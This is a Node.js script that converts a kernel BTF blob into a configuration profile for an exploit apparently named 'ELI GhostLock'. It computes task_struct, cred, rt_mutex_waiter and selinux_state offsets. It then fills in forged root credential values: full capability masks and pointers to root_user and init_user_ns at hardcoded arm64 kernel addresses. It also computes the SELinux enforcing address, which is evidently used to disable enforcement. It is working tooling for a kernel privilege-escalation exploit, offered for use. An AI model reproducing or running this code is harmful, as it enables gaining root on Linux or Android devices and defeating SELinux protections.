#!/usr/bin/env node
// SPDX-License-Identifier: GPL-3.0-or-later
// Convert a kernel BTF blob into the ELI GhostLock JSON profile config.
// Usage: node btf_to_cfg.js <vmlinux.btf> <base_cfg.json> <out_cfg.json> [--waiter-off N]
// - Fills task_struct/cred/selinux_enforcing/rt_mutex_waiter geometry from BTF.
// - Keeps ELI offsets (kallsyms) and builds ref*_image from known symbol offsets.
'use strict';
const fs = require('fs');

const KINDS = ['UNKN','INT','PTR','ARRAY','STRUCT','UNION','ENUM','FWD','TYPEDEF','VOLATILE','CONST','RESTRICT','FUNC','FUNC_PROTO','VAR','DATASEC','FLOAT','DECL_TAG','TYPE_TAG','ENUM64'];
const IMAGE_BASE = 0xFFFFFFC008000000n;
const TWO64 = 1n << 64n;
// ELI symbol offsets relative to _text (from /proc/kallsyms via init shellcode)
const SYM_OFF = {
  root_user: 0x2d24320n,
  init_user_ns: 0x31f8360n,
  init_ucounts: 0x2d25b40n,
  init_groups: 0x2d256d8n,
};
const CRED_REF_FIELD_TO_SYMBOL = {
  user: 'root_user',
  user_ns: 'init_user_ns',
  ucounts: 'init_ucounts',
  group_info: 'init_groups',
};

function parseBTF(b) {
  const magic = b.readUInt16LE(0);
  if (magic !== 0xeb9f) throw new Error('bad BTF magic 0x' + magic.toString(16));
  const hdrLen = b.readUInt32LE(4);
  const typeOff = b.readUInt32LE(8), typeLen = b.readUInt32LE(12);
  const strOff = b.readUInt32LE(16), strLen = b.readUInt32LE(20);
  const typesStart = hdrLen + typeOff, typesEnd = typesStart + typeLen;
  const strs = b.subarray(hdrLen + strOff, hdrLen + strOff + strLen);
  const str = off => { if (off >= strs.length) return '?'; let e = off; while (e < strs.length && strs[e] !== 0) e++; return strs.subarray(off, e).toString('utf8'); };
  const types = [null];
  let p = typesStart;
  while (p < typesEnd) {
    const nameOff = b.readUInt32LE(p), info = b.readUInt32LE(p + 4), sizeType = b.readUInt32LE(p + 8);
    p += 12;
    const vlen = info & 0xffff, kind = (info >>> 24) & 0x1f, kindFlag = (info >>> 31) & 1;
    const t = { id: types.length, name: str(nameOff), kind, kindName: KINDS[kind] || ('K' + kind), vlen, kindFlag, sizeType, members: [] };
    switch (kind) {
      case 1: p += 4; break;
      case 3: p += 12; break;
      case 4: case 5:
        for (let i = 0; i < vlen; i++) {
          const mName = str(b.readUInt32LE(p)), mType = b.readUInt32LE(p + 4), mOff = b.readUInt32LE(p + 8);
          p += 12;
          const bitOff = kindFlag ? (mOff & 0xffffff) : mOff;
          const bitSize = kindFlag ? (mOff >>> 24) : 0;
          t.members.push({ name: mName, type: mType, bitOff, bitSize });
        }
        break;
      case 6: p += vlen * 8; break;
      case 13: p += vlen * 8; break;
      case 14: p += 4; break;
      case 15: p += vlen * 12; break;
      case 17: p += 4; break;
      case 19: p += vlen * 12; break;
      default: break;
    }
    types.push(t);
  }
  return { types, str };
}
function resolve(types, id) {
  const seen = new Set();
  while (id && !seen.has(id)) {
    seen.add(id);
    const t = types[id];
    if (!t) return null;
    if ([8,9,10,11,18].includes(t.kind)) { id = t.sizeType; continue; }
    return t;
  }
  return types[id] || null;
}
function findStruct(types, name) {
  const m = types.filter(t => t && t.kind === 4 && t.name === name);
  if (!m.length) throw new Error('struct not found in BTF: ' + name);
  if (m.length > 1) console.error(`warning: multiple struct ${name} found (${m.length}), using first id=${m[0].id}`);
  return m[0];
}
function memberOffsets(t) {
  const out = {};
  for (const m of t.members) {
    if (!m.name) continue;
    if (m.bitOff % 8 !== 0) continue; // skip bitfields (not needed for target fields)
    out[m.name] = m.bitOff / 8;
  }
  return out;
}
function signed64(u) { return u >= (1n << 63n) ? u - TWO64 : u; }

function main() {
  const args = process.argv.slice(2);
  const [btfPath, baseCfgPath, outCfgPath] = args;
  if (!btfPath || !baseCfgPath || !outCfgPath) {
    console.error('usage: node btf_to_cfg.js <vmlinux.btf> <base_cfg.json> <out_cfg.json> [--waiter-off N]');
    process.exit(2);
  }
  let waiterOffArg = null;
  const wi = args.indexOf('--waiter-off');
  if (wi >= 0) waiterOffArg = Number(args[wi + 1]);
  const b = fs.readFileSync(btfPath);
  const { types } = parseBTF(b);
  const cfg = JSON.parse(fs.readFileSync(baseCfgPath, 'utf8'));

  const task = findStruct(types, 'task_struct');
  const cred = findStruct(types, 'cred');
  const waiter = findStruct(types, 'rt_mutex_waiter');
  const mm = (() => { try { return findStruct(types, 'mm_struct'); } catch { return null; } })();
  let selinux = null;
  try { selinux = findStruct(types, 'selinux_state'); } catch { console.error('warning: selinux_state not in BTF (CONFIG_SECURITY_SELINUX may be modular/absent?)'); }

  const tOff = memberOffsets(task), cOff = memberOffsets(cred), wOff = memberOffsets(waiter);
  const TASK_FIELDS = ['prio','normal_prio','sched_task_group','pi_lock','pi_waiters','pi_top_task','pi_blocked_on','pid','tgid','atomic_flags','real_cred','cred','comm','tasks','seccomp'];
  cfg.task_struct = {};
  for (const f of TASK_FIELDS) {
    if (tOff[f] === undefined) throw new Error('task_struct.' + f + ' missing in BTF');
    cfg.task_struct[f] = tOff[f];
  }

  // cred: copy_size from BTF size; usage_offset = offset of 'usage' (0 expected);
  // caps_offset = offset of cap_permitted (init_cred has cap_inheritable=0, permitted/effective/bset=full);
  // ref offsets/images from the 4 reference pointer fields sorted by offset.
  const credSize = cred.sizeType;
  if (cOff.usage === undefined) throw new Error('cred.usage missing in BTF');
  if (cOff.cap_permitted === undefined) throw new Error('cred.cap_permitted missing in BTF');
  const refFields = Object.entries(CRED_REF_FIELD_TO_SYMBOL)
    .map(([field, sym]) => ({ field, sym, off: cOff[field] }))
    .filter(x => x.off !== undefined)
    .filter(x => x.field !== 'security') // security pointer is not part of the 4 refs (NULL in init_cred)
    .sort((a, b2) => a.off - b2.off);
  if (refFields.length !== 4) throw new Error('expected 4 cred reference pointers, got ' + refFields.length + ': ' + JSON.stringify(refFields));
  cfg.cred = cfg.cred || {};
  cfg.cred.copy_size = credSize;
  cfg.cred.usage_offset = cOff.usage;
  cfg.cred.usage_value = 256;
  cfg.cred.caps_offset = cOff.cap_permitted;
  cfg.cred.caps_count = 3;
  cfg.cred.caps_value = 2199023255551;
  cfg.cred.ref_count = 4;
  for (let i = 0; i < 4; i++) {
    const r = refFields[i];
    const image = IMAGE_BASE + SYM_OFF[r.sym];
    cfg.cred[`ref${i}_offset`] = r.off;
    cfg.cred[`ref${i}_image`] = Number(signed64(image));
  }

  // selinux_state: enforcing offset should be 0; add it to kallsyms selinux_state offset.
  let selinuxBase = cfg.offset.selinux_enforcing;
  let enforcingOff = 0, initializedOff = null, checkreqprotOff = null;
  if (selinux) {
    const sOff = memberOffsets(selinux);
    enforcingOff = sOff.enforcing ?? 0;
    initializedOff = sOff.initialized ?? null;
    checkreqprotOff = sOff.checkreqprot ?? null;
    // base config selinux_enforcing currently = selinux_state symbol offset (enforcing@0)
    if (enforcingOff !== 0) {
      console.error(`warning: enforcing offset is ${enforcingOff}, adjusting selinux_enforcing`);
      selinuxBase += enforcingOff;
    }
  }
  cfg.offset.selinux_enforcing = selinuxBase;

  // multicast geometry: task_offset/lock_offset from rt_mutex_waiter BTF
  if (wOff.task === undefined || wOff.lock === undefined) throw new Error('rt_mutex_waiter.task/lock missing in BTF');
  if (cfg.route && cfg.route.multicast_waiter) {
    cfg.route.multicast_waiter.task_offset = wOff.task;
    cfg.route.multicast_waiter.lock_offset = wOff.lock;
    if (waiterOffArg !== null) cfg.route.multicast_waiter.waiter_off = waiterOffArg;
  }

  fs.writeFileSync(outCfgPath, JSON.stringify(cfg, null, 2) + '\n');
  console.log(`BTF structs: task_struct size=0x${task.sizeType.toString(16)} cred size=0x${credSize.toString(16)} rt_mutex_waiter size=0x${waiter.sizeType.toString(16)}` + (mm ? ` mm_struct size=0x${mm.sizeType.toString(16)} (${mm.sizeType})` : ''));
  console.log(`task_struct offsets: ${TASK_FIELDS.map(f => `${f}=${tOff[f]}`).join(' ')}`);
  console.log(`cred fields: ${Object.entries(cOff).map(([k,v])=>`${k}=${v}`).join(' ')}`);
  console.log(`cred derived: copy_size=${credSize} usage_offset=${cOff.usage} caps_offset=${cOff.cap_permitted} refs=${JSON.stringify(refFields.map(r => ({ off: r.off, field: r.field, sym: r.sym, image: '0x' + (IMAGE_BASE + SYM_OFF[r.sym]).toString(16) })))}`);
  console.log(`rt_mutex_waiter: task=${wOff.task} lock=${wOff.lock}` + (selinux ? ` selinux_state: enforcing=${enforcingOff} checkreqprot=${checkreqprotOff} initialized=${initializedOff} size=0x${selinux.sizeType.toString(16)}` : ' selinux_state=not-in-BTF'));
  console.log(`wrote ${outCfgPath}`);
}
main();
